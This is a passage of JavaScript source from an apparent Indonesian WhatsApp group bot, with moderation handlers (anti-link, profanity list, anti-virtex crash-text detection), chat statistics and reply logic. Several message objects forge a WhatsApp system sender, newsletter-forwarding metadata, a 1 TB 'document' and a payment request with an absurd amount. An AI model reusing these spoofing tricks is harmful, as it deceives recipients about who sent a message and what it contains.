          remoteJid: "0@s.whatsapp.net"
        } : {}),
        id: `${Date.now()}-${Math.random().toString(36).slice(2)}`
      },
      message: {
        requestPaymentMessage: {
          currencyCodeIso4217: 'USD',
          amount1000: 999999999999999999999999999,
          requestFrom: '0@s.whatsapp.net',
          noteMessage: {
            extendedTextMessage: {
              text: `𝗫𝗡𝗔𝗟𝗭`
            }
          },
          expiryTimestamp: 99999999999999,
          amount: {
            value: 91929291929,
            offset: 1000,
            currencyCode: 'INR'
          }
        }
      },
      status: 1,
      participant: "0@s.whatsapp.net"
    }
    const fj = {

      key: {

        participant: "0@s.whatsapp.net",

        remoteJid: "status@broadcast"

      },

      message: {

        videoMessage: {

          caption: "XnalzNotDev 亲爱的她 ",

          seconds: 5,

          mimetype: "video/mp4",

          jpegThumbnail: readProjectAsset('media/xnalz.png')

        }

      }

    }
    const fmusik = {
      key: {
        participant: "0@s.whatsapp.net",
        remoteJid: "status@broadcast"
      },
      message: {
        extendedTextMessage: {
          text: "🎧 XnalzNotDev ( ready )"
        }
      }
    }
    const flive = {
      key: {
        participant: "0@s.whatsapp.net",
        remoteJid: "status@broadcast"
      },
      message: {
        orderMessage: {
          itemCount: 2026,
          status: 1,
          surface: 1,
          message: `WISS XnalzNotDev
開発者による最新のスクリプト`,
          orderTitle: "WhatsApp Bot Developer",
          sellerJid: "6283116282076@s.whatsapp.net"
        }
      }
    }
    const fpay = {
      key: {
        participant: `0@s.whatsapp.net`,
        ...(m.chat ? {
          remoteJid: "0@s.whatsapp.net"
        } : {}),
        id: `${Date.now()}-${Math.random().toString(36).slice(2)}`
      },
      message: {
        requestPaymentMessage: {
          currencyCodeIso4217: 'USD',
          amount1000: 0,
          requestFrom: '0@s.whatsapp.net',
          noteMessage: {
            extendedTextMessage: {
              text: `XnalzNotDev 35.000IDR`
            }
          },
          expiryTimestamp: 99999999999999,
          amount: {
            value: 91929291929,
            offset: 1000,
            currencyCode: 'INR'
          }
        }
      },
      status: 1,
      participant: "0@s.whatsapp.net"
    }
    const fchannel = {
      key: {
        participant: "0@s.whatsapp.net",
        remoteJid: "status@broadcast"
      },
      message: {
        newsletterAdminInviteMessage: {
          newsletterJid: "120363426041078526@newsletter",
          newsletterName: "$ cd ./root/¡χηαℓz¿ 彡",
          caption: "Developer WhatsApp Bot",
          inviteExpiration: 0
        }
      }
    }
    const fquoted = {
      key: {
        remoteJid: 'status@broadcast',
        fromMe: false,
        participant: '0@s.whatsapp.net'
      },
      message: {
        groupInviteMessage: {
          groupJid: "120363370626418572@g.us",
          inviteCode: "974197419741",
          inviteExpiration: "97419741",
          groupName: null,
          caption: "created by xnalz",
          jpegThumbnail: null
        }
      }
    };

    const seto = {
      key: {
        participant: `0@s.whatsapp.net`,
        ...(botNumber ? {
          remoteJid: `status@broadcast`
        } : {})
      },
      message: {
        'contactMessage': {
          'displayName': `XnalzNotDev`,
          'vcard': `BEGIN:VCARD\nVERSION:3.0\nN:XL;ttname,;;;\nFN:ttname\nitem1.TEL;waid=6283116282076:6283116282076\nitem1.X-ABLabel:Ponsel\nEND:VCARD`,
          sendEphemeral: true
        }}
    }

    const peler = {
      key: {
        remoteJid: "status@broadcast",
        participant: "0@s.whatsapp.net"
      },
      message: {
        extendedTextMessage: {
          text: text || ''
        }
      }
    };

    const sockbut = (anu) => {
      const { message, key } = generateWAMessageFromContent(
        m.chat,
        {
          interactiveMessage: {
            body: { text: anu },
            footer: { text: `Xeryuu-Ai` },
            nativeFlowMessage: {
              buttons: [{ text: "XnalzNotDev" }]
            }
          }
        },
        { quoted: peler }
      );

      conn.relayMessage(m.chat, { viewOnceMessage: { message } }, { messageId: key.id });
    };

    const qloc = {
      key: {
        remoteJid: '0@s.whatsapp.net',
        fromMe: false,
        id: '4B6CE60895B0D5C04D9FF7CB05566293',
        participant: '0@s.whatsapp.net'
      },
      message: {
        stickerPackMessage: {
          name: 'Xeryuu',
          stickerPackId: '6793b295-854b-47d3-beea-932fcdb36cf4',
          stickerPackSize: 3,
          thumbnailHeight: 252,
          thumbnailWidth: 252,
          trayIconFileName: '',
          thumbnail: true,
          contextInfo: {}
        }
      }
    };

    if (
      m.isGroup &&
      !m.key?.fromMe &&
      !isCreator
    ) {
      try {

        if (!global.db.chats) {
          global.db.chats = {}
        }

        if (!global.db.chats[m.chat]) {
          global.db.chats[m.chat] = {}
        }

        if (
          !('antipromosi' in global.db.chats[m.chat])
        ) {
          global.db.chats[m.chat].antipromosi = false
        }

        const handled =
          await handleAntiPromosi({
            conn,
            m,
            body: String(
              m.text ||
              m.caption ||
              body ||
              ''
            ),
            groupMetadata,
            isAdmins,
            isCreator,
            isBotAdmins,
            enabled:
            global.db.chats[m.chat].antipromosi === true
          })

        if (handled) {
          return
        }

      } catch (error) {
        console.error(
          '[ANTI-PROMOSI ERROR]',
          error
        )
      }
    }

    if (
      m.isGroup &&
      !m.key?.fromMe &&
      !isCreator &&
      !isAdmins &&
      global.db?.groups?.[m.chat]?.antivirtex === true
    ) {
      const virtexText = String(m.text || m.caption || '');
      if (virtexText.length > 0) {
        try {
          const result = analyzeVirtex(virtexText, { minScore: 6 });
          if (result.detected) {
            console.warn(
              `[ANTI-VIRTEX] ${m.sender} | score=${result.score} | length=${result.length} | ${result.reasons.join('; ')}`
            );

            if (isBotAdmins) {
              try {
                await conn.sendMessage(m.chat, { delete: m.key });
              } catch (deleteError) {
                console.error('[ANTI-VIRTEX DELETE ERROR]', deleteError?.stack || deleteError);
              }

              try {
                await conn.groupParticipantsUpdate(m.chat, [m.sender], 'remove');
              } catch (kickError) {
                console.error('[ANTI-VIRTEX KICK ERROR]', kickError?.stack || kickError);
                await conn.sendMessage(m.chat, {
                  text: `⚠️ AntiVirtex mendeteksi pesan berbahaya dari @${String(m.sender).split('@')[0]}, tetapi bot gagal mengeluarkan pengirim. Pastikan bot masih admin grup.`,
                  mentions: [m.sender]
                }).catch(() => {});
              }

              await conn.sendMessage(m.chat, {
                text: `🛡️ *ANTI-VIRTEX — TINDAKAN OTOMATIS*\n\nPesan dengan pola simbol/karakter berbahaya dihapus dan pengirim dikeluarkan.\n\n👤 Pengirim: @${String(m.sender).split('@')[0]}\n⚠️ Skor deteksi: ${result.score}\n🔎 Alasan:\n• ${result.reasons.join('\n• ')}`,
                mentions: [m.sender]
              }, { quoted: qtoko }).catch(error => console.error('[ANTI-VIRTEX NOTICE ERROR]', error?.message || error));
            } else {
              console.warn('[ANTI-VIRTEX] Cocok terdeteksi tetapi bot bukan admin; tidak bisa menghapus/kick.');
            }
            return;
          }
        } catch (error) {
          console.error('[ANTI-VIRTEX ERROR]', error?.stack || error);
        }
      }
    }

    if (m.isGroup) {

      const body = m.text || m.caption || ""
        var link = /chat\.whatsapp\.com|buka tautaniniuntukbergabungkegrupwhatsapp/gi

      if (link.test(body) && !isCreator && !isAdmins && isBotAdmins && !m.fromMe) {

        var gclink = "https://chat.whatsapp.com/" + await conn.groupInviteCode(m.chat)
        var isLinkThisGc = new RegExp(gclink, 'i')
        if (isLinkThisGc.test(body)) return

        if (antilinkGroups.includes(m.chat)) {
          await conn.sendMessage(m.chat, { delete: m.key })
          await replyV1("🚫 Link grup terdeteksi!")
        }

        if (AntiLinkKick.includes(m.chat)) {
          await conn.sendMessage(m.chat, { delete: m.key })
          await conn.groupParticipantsUpdate(m.chat, [m.sender], "remove")
        }
      }
    }

    const tebak = async (teks) => {
      return conn.sendMessage(m.chat, {
        text: teks,
        mentions: [m.sender],
        contextInfo: {
          isForwarded: true,
          forwardingScore: 256,
          forwardedNewsletterMessageInfo: {
            newsletterJid: '120363426041078526@newsletter',
            newsletterName: `$ cd ./root/¡χηαℓz¿ 彡`,
            serverMessageId: -1
          },
          externalAdReply: {
            showAdAttribution: false,
            title: "Xeryuu-Md V18 × Sendrich",
            body: "created by: XnalzNotDev",
            thumbnail: readProjectAsset('media/xeryuu.png'),
            mediaType: 1,
            renderLargerThumbnail: false
          }
        }
      }, {
        quoted: m
      })
    }

    const dbDir = projectPath('database')
    const filePath = projectPath('database', 'antitoxic.json')
    if (!fs.existsSync(dbDir)) {
      fs.mkdirSync(dbDir, { recursive: true })
    }
    if (!fs.existsSync(filePath)) {
      fs.writeFileSync(filePath, JSON.stringify({}, null, 2))
    }
    let antitoxic = readProjectJson(filePath, {})
    if (!antitoxic || typeof antitoxic !== 'object' || Array.isArray(antitoxic)) antitoxic = {}
    function saveAntiToxic() {
      fs.mkdirSync(path.dirname(filePath), { recursive: true })
      fs.writeFileSync(filePath, JSON.stringify(antitoxic, null, 2))
    }

    if (m.isGroup && !m.key.fromMe && antitoxic[m.chat]?.active) {
      const toxicWords = [
        'anjing','babi','kontol','memek','bangsat','goblok','tolol','ngentot',
        'idiot','kampret','keparat','jembut','pepek','peler','pantek','lonte',
        'setan','dajjal','asu','sinting','bodoh','bacot','tai','fuck','bitch',
        'cukimak','sialan','dongo','kimak','pler','titit','anjir','pantat',
        'njir','kntl','memk','bangke','bgst','pukimak'
      ]
      const body = m.text?.toLowerCase() || ''
        const found = toxicWords.find(word => body.includes(word))
      if (found) {
        const user = m.sender
        const warn = (antitoxic[m.chat].warnings[user] || 0) + 1
        antitoxic[m.chat].warnings[user] = warn
        saveAntiToxic()
        try {
          await conn.sendMessage(m.chat, { delete: m.key })
        } catch (e) {
          console.log('Gagal hapus pesan:', e)
        }
        if (warn >= 5) {
          await conn.sendMessage(m.chat, {
            text: `❌ @${user.split('@')[0]} sudah toxic 5x dan akan dikeluarkan!`,
            mentions: [user]
          })
          try {
            await conn.groupParticipantsUpdate(m.chat, [user], 'remove')
          } catch (e) {
            await replyV1('Gagal kick. Bot bukan admin?')
          }
          delete antitoxic[m.chat].warnings[user]
          saveAntiToxic()
        } else {
          await conn.sendMessage(m.chat, {
            text: `⚠️ Kata toxic terdeteksi: *${found}*\nPeringatan ke-${warn} untuk @${user.split('@')[0]}`,
            mentions: [user]
          })
        }
      }
    }

    if (m.isGroup && !m.key.fromMe) {

      if (!antilink[m.chat]) antilink[m.chat] = { antilinkall:false, warnings:{} }

      if (antilink[m.chat].antilinkall) {

        const isLink = /(https?:\/\/|www\.|wa\.me|t\.me|chat\.whatsapp\.com|whatsapp\.com|instagram\.com|youtube\.com|facebook\.com|vt\.tiktok\.com)/i.test(body)

        if (isLink) {
          const normalizeJid = jid => {
            if (!jid) return ''
            return jid.split(':')[0].split('@')[0]
          }
          const senderNumber = normalizeJid(m.sender)
          const senderParticipant = groupMetadata?.participants?.find(p => {
            return normalizeJid(p.id) === senderNumber
          })

          if (!isAdmins && !isOwner) {
            try {
              await conn.sendMessage(m.chat, { delete: m.key })
            } catch (deleteError) {
              console.warn('[ANTILINK] Gagal menghapus pesan:', deleteError?.message || deleteError)
            }

            await conn.sendMessage(m.chat, {
              text: `⚠️ Link terdeteksi dari @${m.sender.split("@")[0]}`,
              mentions: [m.sender]
            })
          }

        }

      }

    }

    try {
      xeryuuExtension.restoreTimers(
        conn,
        (chat, timeoutText) => replyV1(
          timeoutText,
          { chatOverride: chat, includeSenderMention: false, quoted: null, fallbackQuoted: null }
        )
      )
      gameHub.restoreLegacyTimers(conn, (chat, timeoutText, quoteMessage) => replyV1(timeoutText, {
        chatOverride: chat,
        includeSenderMention: false,
        quoted: quoteMessage || null,
        fallbackQuoted: quoteMessage || null
      }))
      await gameHub.processLegacyAnswer({
        conn,
        m,
        body,
        reply: (message, options = {}) => replyV1(message, options),
        rewardLimit: (jid, amount) => {
          const user = global.db?.users?.[jid]
          if (!user) return
          user.limit = (user.limit || 0) + Number(amount || 0)
        }
      })
    } catch (err) {
      console.error('Error Game Module:', err.message)
    }
    try {
      const handledCaklontong = await caklontongService.processAnswer({
        conn, m, body, isCmd,
        reply: (message, options = {}) => replyV1(message, options)
      })
      if (handledCaklontong) return
    } catch (err) {
      console.error('[CAKLONTONG ANSWER]', err?.stack || err)
    }

    const antichannelFile = projectPath('antichannel.json')
    if (!fs.existsSync(antichannelFile)) fs.writeFileSync(antichannelFile, JSON.stringify({}, null, 2))
    let antichannel = readProjectJson(antichannelFile, {})
    if (!antichannel || typeof antichannel !== 'object' || Array.isArray(antichannel)) antichannel = {}
    function saveAntichannel() {
      fs.writeFileSync(antichannelFile, JSON.stringify(antichannel, null, 2))
    }
    if (m.isGroup && !m.key.fromMe && antichannel[m.chat]?.antichannel) {
      const body = m.text || ''
        const isChannelLink = body.match(/https:\/\/whatsapp\.com\/channel\/[A-Za-z0-9]+/gi)
      const messageType = Object.keys(m.message || {})[0]
      const ctxInfo = m.message?.[messageType]?.contextInfo || {}
      const isSharedFromChannel =
        m.isForwarded ||
        ctxInfo.forwardingScore > 0 ||
        !!ctxInfo.forwardedNewsletterMessageInfo
      if (isChannelLink || isSharedFromChannel) {
        const groupMetadata = await conn.groupMetadata(m.chat);
        const adminParticipant = groupMetadata.participants.find(p => participantMatchesMessage(p, m))
        const isAdmin = adminParticipant?.admin
        if (!isAdmin) {
          const user = m.sender
          const warn = (antichannel[m.chat].warnings?.[user] || 0) + 1
          antichannel[m.chat].warnings = antichannel[m.chat].warnings || {}
          antichannel[m.chat].warnings[user] = warn
          saveAntichannel()

          try {
            await conn.sendMessage(m.chat, { delete: m.key })
          } catch (e) {
            console.log('Gagal hapus pesan:', e)
          }
          if (warn >= 5) {
            await conn.sendMessage(m.chat, {
              text: `❌ @${user.split('@')[0]} sudah melanggar 5x dan akan dikeluarkan!`,
              mentions: [user]
            })
            try {
              await conn.groupParticipantsUpdate(m.chat, [user], 'remove')
            } catch (e) {
              await replyV1('Gagal kick. Bot bukan admin?')
            }
            delete antichannel[m.chat].warnings[user]
            saveAntichannel()
          } else {
            await conn.sendMessage(m.chat, {
              text: `⚠️ Postingan dari Channel WhatsApp terdeteksi!\nPeringatan ke-${warn} untuk @${user.split('@')[0]}`,
              mentions: [user]
            })
          }
        }
      }
    }

    const statsFolder = path.join(__dirname, './db')
    const statsFile = path.join(statsFolder, 'groupStats.json')
    if (!fs.existsSync(statsFolder)) fs.mkdirSync(statsFolder)
    if (!fs.existsSync(statsFile)) fs.writeFileSync(statsFile, '{}')
    function loadStats() {
      const data = readProjectJson(statsFile, {})
      return data && typeof data === 'object' && !Array.isArray(data) ? data : {}
    }
    function saveStats(data) {
      fs.writeFileSync(statsFile, JSON.stringify(data, null, 2))
    }
    function updateStats(groupId, senderId) {
      const data = loadStats()
      const today = new Date().toISOString().slice(0, 10)
      if (!data[groupId]) data[groupId] = {}
      if (!data[groupId][today]) data[groupId][today] = {}
      if (!data[groupId][today][senderId]) data[groupId][today][senderId] = 0
      data[groupId][today][senderId]++
      saveStats(data)
    }
    function getTodayStats(groupId) {
      const data = loadStats()
      const today = new Date().toISOString().slice(0, 10)
      return data[groupId]?.[today] || {}
    }

    const userChatStatsFile = path.join(statsFolder, 'userChatStats.json')
    if (!fs.existsSync(userChatStatsFile)) fs.writeFileSync(userChatStatsFile, '{}')
    function loadUserChatStats() {
      const data = readProjectJson(userChatStatsFile, {})
      return data && typeof data === 'object' && !Array.isArray(data) ? data : {}
    }
    function updateUserChatStats(chat, senderId, isGroupChat) {
      if (!senderId) return
      try {
        const data = loadUserChatStats()
        const entry = data[senderId] && typeof data[senderId] === 'object'
          ? data[senderId]
          : { totalChats: 0, totalGroupChats: 0, totalPrivateChats: 0, groups: {} }
        entry.totalChats = Math.max(0, Number(entry.totalChats) || 0) + 1
        if (isGroupChat) {
          entry.totalGroupChats = Math.max(0, Number(entry.totalGroupChats) || 0) + 1
          if (!entry.groups || typeof entry.groups !== 'object' || Array.isArray(entry.groups)) entry.groups = {}
          entry.groups[chat] = true
        } else {
          entry.totalPrivateChats = Math.max(0, Number(entry.totalPrivateChats) || 0) + 1
        }
        entry.lastMessageAt = Date.now()
        data[senderId] = entry
        fs.writeFileSync(userChatStatsFile, JSON.stringify(data, null, 2))
      } catch (error) {
        console.error('[USER CHAT STATS]', error?.message || error)
      }
    }

    if (m.isGroup) updateStats(m.chat, m.sender)
    updateUserChatStats(m.chat, m.sender, Boolean(m.isGroup))

    if (m.isGroup && db.settings.autopromosi == true) {
      if (String(m?.text || body || '').includes("https://") && !m.fromMe) {
        await conn.sendMessage(m.chat, {text: `
*XnalzNotDev*

- *Panel Pterodactyl Server Private*
- *Panel Pterodactyl Server Pubclic*
- *Script Bot WhatsApp*
- *SubDomain (Request Nama Domain)*
- *Nokos WhatsApp + Service Lain (Tergantung Stok!)*
- *Jasa Install Panel Pterodactyl*
-  *Dan Lain Lain Langsung Tanyakan Saja.*

`}, {quoted: null})
      }}

    if (!isCmd) {
      let check = list.find(e => e.cmd == body.toLowerCase())
      if (check) {
        await replyV1(check.respon)
      }}

    const {
      addResponList, delResponList, isAlreadyResponList, isAlreadyResponListGroup, sendResponList,
      updateResponList, getDataResponList, listResponList, normalizeKey: normalizeListKey
    } = listModule.default
    let db_respon_list = readProjectJson('library/database/list-message.json', [])
    if (!Array.isArray(db_respon_list)) db_respon_list = []
    function pickRandom(list) {
      return list[Math.floor(list.length * Math.random())]
    }
    const vircion = '•'

    const example = (teks) => {
      return `Example Command :\n${prefix+command} ${teks}\n`
    }

    conn.sendFile = async (jid, path, filename = '', caption = '', quoted, ptt = false, options = {}) => {
      let type = await conn.getFile(path, true);
      let { res, data: file, filename: pathFile } = type;

      if (res && res.status !== 200 || file.length <= 65536) {
        try {
          throw {
            json: JSON.parse(file.toString())
          };
        } catch (e) {
          if (e.json) throw e.json;
        }
      }

      let opt = {
        filename
      };

      if (quoted) opt.quoted = quoted;
      if (!type) options.asDocument = true;

      let mtype = '',
      mimetype = type.mime,
      convert;

      if (/webp/.test(type.mime) || (/image/.test(type.mime) && options.asSticker)) mtype = 'sticker';
      else if (/image/.test(type.mime) || (/webp/.test(type.mime) && options.asImage)) mtype = 'image';
      else if (/video/.test(type.mime)) mtype = 'video';
      else if (/audio/.test(type.mime)) {
        convert = await (ptt ? toPTT : toAudio)(file, type.ext);
        file = convert.data;
        pathFile = convert.filename;
        mtype = 'audio';
        mimetype = 'audio/ogg; codecs=opus';
      } else mtype = 'document';

      if (options.asDocument) mtype = 'document';

      delete options.asSticker;
      delete options.asLocation;
      delete options.asVideo;
      delete options.asDocument;
      delete options.asImage;

      let message = { ...options, caption, ptt, [mtype]: { url: pathFile }, mimetype };
      let m;

      try {
        m = await conn.sendMessage(jid, message, { ...opt, ...options });
      } catch (e) {

        m = null;
      } finally {
        if (!m) m = await conn.sendMessage(jid, { ...message, [mtype]: file }, { ...opt, ...options });
        file = null;
        return m;
      }
    }

    function generateRandomPassword() {
      const characters = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789@#%^&*';
      const length = 10;
      let password = '';
      for (let i = 0; i < length; i++) {
        const randomIndex = Math.floor(Math.random() * characters.length);
        password += characters[randomIndex];
      }
      return password;
    }

    function handleFeatureToggle(feature, command) {
      if (!m.isGroup) return replyV1(mess.group);
      if (!isAdmins && !isOwner) return replyV1(mess.admin);
      if (args.length < 1) return replyV1('ketik on untuk mengaktifkan\nketik off untuk menonaktifkan');

      if (args[0] === 'on') {
        db.chats[from][feature] = true;
        return replyV1(`is enabled`);
      } else if (args[0] === 'off') {
        db.chats[from][feature] = false;
        return replyV1(`is disabled`);
      }
    }

    function generateRandomNumber(min, max) {
      return Math.floor(Math.random() * (max - min + 1)) + min;
    }

    const sendLocalMenuAudio = async (quotedMessage = m) => {
      const localAudio = readProjectAsset('media/menu.mp3');
      if (!Buffer.isBuffer(localAudio) || localAudio.length === 0) {
        console.warn('[MENU AUDIO] media/menu.mp3 tidak ditemukan atau kosong.');
        return false;
      }
      try {
        await conn.sendMessage(m.chat, {
          audio: localAudio,
          mimetype: 'audio/mpeg',
          ptt: false
        }, quotedMessage?.key && quotedMessage?.message ? { quoted: quotedMessage } : undefined);
        return true;
      } catch (error) {
        console.warn('[MENU AUDIO SEND]', error?.message || error);
        return false;
      }
    };

    const KataAudio = async (content, audioUrl = null) => {
      await conn.sendMessage(m.chat, {
        text: content,
        mentions: [m.sender],
        contextInfo: {
          isForwarded: true,
          forwardingScore: 256,
          forwardedNewsletterMessageInfo: {
            newsletterJid: '120363426041078526@newsletter',
            newsletterName: `$ cd ./root/¡χηαℓz¿ 彡`,
            serverMessageId: -1
          },
          externalAdReply: {
            showAdAttribution: false,
            title: "Xeryuu-Md V18 × Sendrich",
            body: "WANT TO EXCECUTOR",
            thumbnail: readProjectAsset('media/xeryuu.png'),
            mediaType: 1,
            renderLargerThumbnail: false
          }
        }
      }, { quoted: m });

      if (!audioUrl) {
        await sendLocalMenuAudio(m);
        return;
      }

      try {
        await conn.sendMessage(m.chat, {
          audio: { url: audioUrl },
          mimetype: 'audio/mpeg',
          ptt: false
        }, { quoted: m });
      } catch (audioError) {
        console.warn('[KATA AUDIO CUSTOM URL]', audioError?.message || audioError, '- memakai audio lokal.');
        await sendLocalMenuAudio(m);
      }
    };

    const audio = async (content) => {
      const localAudio = readProjectAsset('media/menu.mp3');
      return conn.sendMessage(m.chat, {
        text: content,
        mentions: [m.sender],
        contextInfo: {
          isForwarded: true,
          forwardingScore: 256,
          forwardedNewsletterMessageInfo: {
            newsletterJid: '120363426041078526@newsletter',
            newsletterName: `$ cd ./root/¡χηαℓz¿ 彡`,
            serverMessageId: -1
          },
          externalAdReply: {
            showAdAttribution: false,
            title: "Xeryuu-Md V18 × Sendrich",
            body: "created by: XnalzNotDev",
            thumbnailUrl: "https://img2.pixhost.to/images/7473/719259099_settomodders.jpg",
            mediaType: 1,
            renderLargerThumbnail: false
          }
        },

        audio: localAudio,
        mimetype: "audio/mpeg",
        ptt: false
      }, { quoted: m });
    };

    async function replyV1(teks, options = {}) {
      try { if (m && typeof m === 'object') { const log = xeryuuReplyLog.get(m) || []; log.push(teks); xeryuuReplyLog.set(m, log); } } catch {}
      const normalizedOptions = options && typeof options === 'object' && !Array.isArray(options)
        ? options
        : {};
      const optionMentions = Array.isArray(normalizedOptions.mentions)
        ? normalizedOptions.mentions
        : [];
      const senderMentions = normalizedOptions.includeSenderMention === false ? [] : [m?.sender];
      const styledText = styleXeryuuReplyText(teks, command);
      const canonicalMentionJid = value => String(value || '').trim().replace(/:\d+(?=@)/, '');
      const mentionCandidates = [...senderMentions, ...optionMentions].filter(value => typeof value === 'string' && value.trim());

      for (const match of String(styledText).matchAll(/@([1-9]\d{4,15})(?!\d)/g)) {
        const number = match[1];
        const known = mentionCandidates.some(jid => canonicalMentionJid(jid).split('@')[0].split(':')[0] === number);
        if (!known) mentionCandidates.push(`${number}@s.whatsapp.net`);
      }
      const mentions = [];
      const seenMentions = new Set();
      for (const jid of mentionCandidates) {
        const canonical = canonicalMentionJid(jid);
        if (!canonical || seenMentions.has(canonical)) continue;
        seenMentions.add(canonical);
        mentions.push(jid);
      }
      const thumbnail = readProjectAsset('media/XeryuMd-thumbnail.jpg');
      const customContextInfo = normalizedOptions.contextInfo && typeof normalizedOptions.contextInfo === 'object'
        ? normalizedOptions.contextInfo
        : {};
      const noAdReply = normalizedOptions.noAdReply === true;
      const targetChat = normalizedOptions.chatOverride || m.chat;
      const defaultQuote = FUN_MENU_REPLY_COMMANDS.has(String(command || '').trim().toLowerCase()) ? qtoko : m;
      const quote = Object.prototype.hasOwnProperty.call(normalizedOptions, 'quoted')
        ? normalizedOptions.quoted
        : defaultQuote;
      const sendOptions = quote ? { quoted: quote } : {};
      const metadataContext = noAdReply ? {} : {
        forwardingScore: 9999,
        isForwarded: false,
        forwardedNewsletterMessageInfo: {
          newsletterJid: global.idSaluran || '120363426041078526@newsletter',
          newsletterName: global.namaSaluran || global.botname || 'Xeryuu-MD',
          serverMessageId: 127
        }
      };
      const fakeDocument = Buffer.from('Xeryuu | MD✨');
      const payload = {
        document: fakeDocument,
        mimetype: 'image/jpg',
        fileName: global.botname || global.botname2 || 'Xeryuu-MD',
        fileLength: 1099511627776,
        caption: styledText,
        mentions,
        contextInfo: {
          ...customContextInfo,
          ...metadataContext,
          ...(Array.isArray(customContextInfo.mentionedJid)
              ? {}
              : (mentions.length ? { mentionedJid: mentions } : {}))
        }
      };
      if (Buffer.isBuffer(thumbnail) && thumbnail.length) payload.jpegThumbnail = thumbnail;

      // Balasan memakai dokumen (butuh upload media). Kalau upload gagal/macet, balasan pertama dulu hilang
      // dan user harus mengetik ulang. Sekarang: batas waktu per percobaan, segarkan koneksi media, lalu
      // jatuh ke teks biasa (tanpa upload) supaya user SELALU dapat balasan.
      // Saat rate guard (index.js) sedang menjeda pengiriman, antrean kirim menahan pesan sampai jeda selesai.
      // Dulu timeout 20 detik tetap berjalan selama jeda sehingga satu balasan memicu 4 kiriman (dokumen,
      // dokumen ulang, teks, teks tanpa kutip) yang semuanya menunggu di antrean lalu terlepas sekaligus
      // begitu jeda habis -> pesan ganda dan rate-overlimit lagi. Sekarang tunggu jeda selesai dulu,
      // baru timeout 20 detik dihitung.
      const rateGuardJeda = () => {
        try { return Boolean(globalThis.waRateGuard?.state?.().paused) } catch { return false }
      }
      const waitRateGuardClear = async () => {
        for (let i = 0; i < 60 && rateGuardJeda(); i += 1) {
          const sisa = Number(globalThis.waRateGuard.state().remainingMs) || 1000
          await new Promise(resolve => setTimeout(resolve, Math.min(sisa + 250, 15000)))
        }
      }
      const isReplyRateLimited = error =>
        rateGuardJeda() ||
        error?.data === 429 ||
        /rate[-_ ]?overlimit|rate[ -]?limit|too many requests|\b429\b/i.test(String(error?.message || error || ''))
      const sendReplyAttempt = async (content, options) => {
        let timer
        await waitRateGuardClear()
        try {
          return await Promise.race([
            conn.sendMessage(targetChat, content, options),
            new Promise((unused, reject) => { timer = setTimeout(() => reject(new Error('kirim balasan timeout 20 detik')), 20000) })
          ])
        } finally {
          clearTimeout(timer)
        }
      }
      const replyErrors = []
      const tryReply = async (label, content, options) => {
        try {
          return { ok: true, value: await sendReplyAttempt(content, options) }
        } catch (error) {
          replyErrors.push(`${label}: ${error?.stack || error?.message || error}`)
          console.warn('[REPLY V1 RETRY]', label, error?.message || error)
          return { ok: false, error }
        }
      }

      let attempt = await tryReply('dokumen', payload, sendOptions)
      if (attempt.ok) return attempt.value

      // Gagal karena WhatsApp membatasi kiriman: jangan menembak 3 kiriman lagi. Tunggu jeda, lalu kirim
      // satu teks biasa saja (tanpa upload media).
      if (isReplyRateLimited(attempt.error)) {
        await waitRateGuardClear()
        const limitedText = { text: styledText, mentions }
        attempt = await tryReply('teks setelah jeda', limitedText, sendOptions)
        if (attempt.ok) return attempt.value
        attempt = await tryReply('teks tanpa kutip', limitedText, {})
        if (attempt.ok) return attempt.value
        console.error('[REPLY V1 ERROR]', replyErrors.join(' | '))
        throw attempt.error
      }

      try {
        const mediaOwner = typeof conn.refreshMediaConn === 'function' ? conn : global.mainSocket
        if (typeof mediaOwner?.refreshMediaConn === 'function') await mediaOwner.refreshMediaConn(true)
      } catch {}

      const fallbackPayload = {
        document: fakeDocument,
        mimetype: 'image/jpg',
        fileName: global.botname || global.botname2 || 'Xeryuu-MD',
        fileLength: 1099511627776,
        caption: styledText,
        mentions,
        contextInfo: {
          ...customContextInfo,
          ...metadataContext
        }
      };
      const fallbackQuote = Object.prototype.hasOwnProperty.call(normalizedOptions, 'fallbackQuoted')
        ? normalizedOptions.fallbackQuoted
        : qtoko;
      attempt = await tryReply('dokumen ulang', fallbackPayload, fallbackQuote ? { quoted: fallbackQuote } : {})
      if (attempt.ok) return attempt.value

      const textPayload = { text: styledText, mentions }
      attempt = await tryReply('teks biasa', textPayload, sendOptions)
      if (attempt.ok) return attempt.value
      attempt = await tryReply('teks tanpa kutip', textPayload, {})
      if (attempt.ok) return attempt.value

      console.error('[REPLY V1 ERROR]', replyErrors.join(' | '))
      throw attempt.error
    }

    function replyV1Safe(...args) {
      return replyV1(...args).catch(error => {
        console.error('[REPLY V1 CALLBACK ERROR]', error?.stack || error);
        return null;
      });
    }
    const replytolak = async (teks, options = {}) => replyV1(teks, options);
    const Reply = async (content, options = {}) => replyV1(content, options);
    const replyXeryuu = async (content, options = {}) => replyV1(content, options);
    const replyXeryuu1 = async (content, options = {}) => replyV1(content, options);
    const replytolak1 = async (content, options = {}) => replyV1(content, options);
    const reply = async (content, options = {}) => replyV1(content, options);
    async function replyprem() {
      return replyV1('🔒 Fitur ini khusus pengguna premium. Hubungi developer untuk informasi akses.');
    }
    async function replyreseller() {
      return replyV1('🔒 Fitur ini khusus pengguna reseller. Hubungi developer untuk informasi akses.');
    }
    async function replyhigh() {
      return replyV1('🔒 Fitur ini khusus pengguna PT/Own. Hubungi developer untuk informasi akses.');
    }
    async function replyall() {
      return replyV1('🔒 Fitur ini memerlukan tier reseller/ADP/PT/Own. Hubungi developer untuk informasi akses.');
    }
    async function replyadminp() {
      return replyV1('🔒 Fitur ini khusus administrator panel. Hubungi developer untuk informasi akses.');
    }

    function normalizeXeryuuMentionJid(value) {
      return String(value || '').trim().replace(/:\d+(?=@)/, '');
    }

    function xeryuuMentionToken(jid) {
      const normalized = normalizeXeryuuMentionJid(jid);
      const local = normalized.split('@')[0].split(':')[0];
      return /^[1-9]\d{4,15}$/.test(local) ? `@${local}` : '';
    }

    async function getXeryuuMentionLabel(conn, jid, fallback = 'Anggota') {
      const resolved = await getXeryuuContactNameSafe(conn, jid, fallback);
      const label = String(resolved || '').replace(/[\r\n\t]/g, ' ').replace(/\s+/g, ' ').trim();
      return !label || /^\+?[0-9 .()-]+$/.test(label) ? fallback : label;
    }

    function withXeryuuTargetMention(message, jid, label = '👤 Target') {
      const token = xeryuuMentionToken(jid);
      if (!token) return { text: String(message || ''), mentions: [] };
      return {
        text: `${String(message || '').trim()}\n\n${label}: ${token}`,
        mentions: [normalizeXeryuuMentionJid(jid)]
      };
    }

